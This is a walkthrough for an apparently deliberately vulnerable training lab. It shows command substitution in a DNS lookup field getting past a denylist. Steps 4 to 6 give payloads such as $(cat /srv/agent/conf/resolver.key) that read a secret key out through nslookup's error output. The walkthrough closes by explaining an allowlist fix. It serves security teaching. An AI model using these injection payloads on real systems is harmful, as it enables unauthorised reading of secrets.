# Walkthrough — DNS lookup: command substitution past a denylist

**Account:** `marcus.chen` (Operator) · **Feature:** Monitoring → DNS lookup · **Worker:** `dns-resolver-01` (Debian, dash)

## 1. Baseline

1. Open **Monitoring → DNS lookup**, enter `db-01.nexaops.internal`, record type **A**, and run it.
   The output is `nslookup`'s: the resolver (`127.0.0.11`, Docker's embedded DNS) and the answer.
2. Look up `does-not-exist.nexaops.internal`. Note the error line:

   ```
   ** server can't find does-not-exist.nexaops.internal: NXDOMAIN
   ```

   nslookup repeats the name it was given. That echo is the output channel for this lab.

## 2. Map the filter

3. Try `db-01.nexaops.internal; id` → *"Hostname contains invalid characters."*
   The same happens for `&`, `|` and line breaks. Separators are filtered.
4. Try `$(echo nexaops)` → the error line reads `server can't find nexaops`.
   Command substitution is not filtered, and it ran before nslookup started. The hostname is inside double
   quotes on the command line, and double quotes do not stop `$(…)` or backticks.

## 3. Find and read the key

5. List the configuration directory:

   ```
   $(ls /srv/agent/conf)
   ```

   Because the substitution sits inside double quotes, the file list stays one argument and nslookup
   prints it in its error line, with the newline between names shown as `\010`:

   ```
   ** server can't find named.conf.local\010resolver.key: NXDOMAIN
   ```

6. Read the key:

   ```
   $(cat /srv/agent/conf/resolver.key)
   ```

   The output contains `** server can't find nxo-xxxxxxxxxxxx: NXDOMAIN`. The `nxo-…` value is the resolver
   key. The lab is solved at this point.

## How completion is detected

Every reset writes a new random key to `resolver.key`. After each lookup, the worker checks whether the
response it is about to return contains the current key. If it does, the key has left the worker through
the application.

## Try it in secure mode

Switch to **Secure** and repeat step 6. NexaOps refuses the value as an invalid host name; ordinary lookups
keep working.

## Why the fix works

The secure version validates `hostname` against a DNS-name grammar (letters, digits, hyphens, dots; full
match), allowlists the record type and executes `["nslookup", f"-type={rtype}", hostname]` without a shell.
A denylist can never enumerate every shell feature; an allowlist only has to describe a valid host name.
